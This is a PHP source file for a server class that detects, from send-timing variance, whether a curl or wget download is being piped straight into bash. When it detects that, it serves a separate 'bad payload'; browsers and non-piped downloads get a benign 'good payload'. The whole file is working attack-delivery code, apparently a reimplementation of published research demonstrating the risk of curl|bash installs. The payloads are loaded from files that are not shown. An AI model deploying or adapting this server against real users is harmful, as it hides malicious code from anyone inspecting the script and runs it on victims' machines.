<?php
/**
 * Bash Server - Server-side detection of curl|bash execution
 * 
 * Copyright (C) 2025 Eric Mann
 * Copyright (C) 2016 Phil (Original Research)
 * 
 * This program is free software: you can redistribute it and/or modify
 * it under the terms of the GNU General Public License as published by
 * the Free Software Foundation, either version 3 of the License, or
 * (at your option) any later version.
 * 
 * This program is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
 * GNU General Public License for more details.
 * 
 * You should have received a copy of the GNU General Public License
 * along with this program.  If not, see <https://www.gnu.org/licenses/>.
 */

declare(strict_types=1);

namespace BashServer;

/**
 * HTTP server that detects curl|bash execution patterns
 */
class Server
{
    private Config $config;
    private DetectionEngine $detector;
    private mixed $serverSocket;
    private bool $running = false;

    public function __construct(Config $config)
    {
        $this->config = $config;
        $this->detector = new DetectionEngine(
            $config->getMinJump(),
            $config->getMaxVariance()
        );
    }

    /**
     * Start the server and listen for connections
     */
    public function start(): void
    {
        $this->createServerSocket();
        $this->running = true;

        $this->log("Server started on {$this->config->getHost()}:{$this->config->getPort()}");
        $this->log("Endpoint: {$this->config->getEndpoint()}");
        $this->log("SSL: " . ($this->config->isSslEnabled() ? 'enabled' : 'disabled'));

        while ($this->running) {
            $clientSocket = @stream_socket_accept($this->serverSocket, -1, $peerName);

            if ($clientSocket === false) {
                continue;
            }

            try {
                $this->handleClient($clientSocket, $peerName);
            } catch (\Exception $e) {
                $this->log("Error handling client {$peerName}: " . $e->getMessage());
            } finally {
                @fclose($clientSocket);
            }
        }
    }

    /**
     * Stop the server
     */
    public function stop(): void
    {
        $this->running = false;
        if ($this->serverSocket) {
            @fclose($this->serverSocket);
        }
    }

    /**
     * Create and configure server socket
     */
    private function createServerSocket(): void
    {
        $context = stream_context_create();

        // Set socket options
        stream_context_set_option($context, 'socket', 'so_reuseaddr', 1);
        stream_context_set_option($context, 'socket', 'so_sndbuf', $this->config->getBufferSize());

        // Configure SSL if enabled
        if ($this->config->isSslEnabled()) {
            stream_context_set_option($context, 'ssl', 'local_cert', $this->config->getCertFile());
            stream_context_set_option($context, 'ssl', 'local_pk', $this->config->getKeyFile());
            stream_context_set_option($context, 'ssl', 'verify_peer', false);
            stream_context_set_option($context, 'ssl', 'verify_peer_name', false);
            stream_context_set_option($context, 'ssl', 'allow_self_signed', true);
        }

        $this->serverSocket = @stream_socket_server(
            $this->config->getListenAddress(),
            $errno,
            $errstr,
            STREAM_SERVER_BIND | STREAM_SERVER_LISTEN,
            $context
        );

        if ($this->serverSocket === false) {
            throw new \RuntimeException("Failed to create server socket: {$errstr} ({$errno})");
        }

        stream_set_blocking($this->serverSocket, true);
    }

    /**
     * Handle individual client connection
     */
    private function handleClient(mixed $clientSocket, string $peerName): void
    {
        $this->log("Connection from {$peerName}");

        // Set socket options
        stream_set_timeout($clientSocket, $this->config->getSocketTimeout());
        stream_set_blocking($clientSocket, true);

        // Read HTTP request
        $request = @fread($clientSocket, 4096);

        if ($request === false || empty($request)) {
            $this->log("No data received from {$peerName}");
            return;
        }

        // Parse HTTP request
        $requestData = $this->parseRequest($request);

        if ($requestData['uri'] !== $this->config->getEndpoint()) {
            $this->log("Invalid endpoint requested: {$requestData['uri']}");
            $this->send404($clientSocket);
            return;
        }

        $this->log("Request for {$requestData['uri']} from {$requestData['user_agent']}");

        // Set socket options for proper detection
        stream_set_blocking($clientSocket, true);
        
        // Import stream as socket to set TCP options
        if (function_exists('socket_import_stream')) {
            $sock = @socket_import_stream($clientSocket);
            if ($sock !== false) {
                @socket_set_option($sock, SOL_TCP, TCP_NODELAY, 1);
                @socket_set_option($sock, SOL_SOCKET, SO_SNDBUF, $this->config->getBufferSize());
            }
        }

        // Create response handler
        $handler = new ResponseHandler($clientSocket, $this->config);

        // Send headers
        $handler->sendHeaders();

        // Load payloads
        $tickerPayload = ResponseHandler::readPayloadFile($this->config->getTickerFile());
        $goodPayload = ResponseHandler::readPayloadFile($this->config->getGoodFile());
        $badPayload = ResponseHandler::readPayloadFile($this->config->getBadFile());

        // Check if request is from curl/wget
        if (!$this->isCurlOrWget($requestData['user_agent'])) {
            $handler->sendChunk($tickerPayload);
            $handler->sendChunk($goodPayload);
            $handler->sendFinalChunk();
            $this->log("Not curl/wget - sending good payload");
            return;
        }

        // Send ticker payload and measure timing
        // Record cumulative time from start (like Python version)
        $startTime = microtime(true);
        $handler->sendChunk($tickerPayload);
        
        // Send padding chunks and record cumulative times
        $timings = $handler->sendPaddingChunksWithTiming($startTime);

        // Analyze timing to detect bash pipe
        $stats = $this->detector->getDetectionStats($timings);
        $detected = $stats['detected'];

        $this->log(sprintf(
            "Variance=%.4f, MaxJump=%.4f, Detected=%s",
            $stats['variance'],
            $stats['max_jump'],
            $detected ? 'YES' : 'NO'
        ));

        // Send appropriate payload based on detection
        if ($detected) {
            $handler->sendChunk($badPayload);
            $this->log("BASH PIPE DETECTED - sending bad payload!");
        } else {
            $handler->sendChunk($goodPayload);
            $this->log("Normal request - sending good payload");
        }

        $handler->sendFinalChunk();
    }

    /**
     * Parse HTTP request
     * 
     * @return array{uri: string, user_agent: string, method: string}
     */
    private function parseRequest(string $request): array
    {
        $lines = explode("\r\n", $request);
        $requestLine = $lines[0] ?? '';

        // Parse request line: GET /path HTTP/1.1
        preg_match('/^(\S+)\s+(\S+)\s+HTTP\//', $requestLine, $matches);
        $method = $matches[1] ?? 'GET';
        $uri = $matches[2] ?? '/';

        // Extract User-Agent
        $userAgent = '';
        foreach ($lines as $line) {
            if (stripos($line, 'User-Agent:') === 0) {
                $userAgent = trim(substr($line, 11));
                break;
            }
        }

        return [
            'method' => $method,
            'uri' => $uri,
            'user_agent' => $userAgent
        ];
    }

    /**
     * Check if User-Agent indicates curl or wget
     */
    private function isCurlOrWget(string $userAgent): bool
    {
        return stripos($userAgent, 'curl') !== false || 
               stripos($userAgent, 'wget') !== false;
    }

    /**
     * Send 404 response
     */
    private function send404(mixed $socket): void
    {
        $response = "HTTP/1.1 404 Not Found\r\n";
        $response .= "Content-Length: 0\r\n";
        $response .= "Connection: close\r\n\r\n";
        @fwrite($socket, $response);
    }

    /**
     * Log message with timestamp
     */
    private function log(string $message): void
    {
        echo sprintf("[%s] %s\n", date('Y-m-d H:i:s'), $message);
    }
}
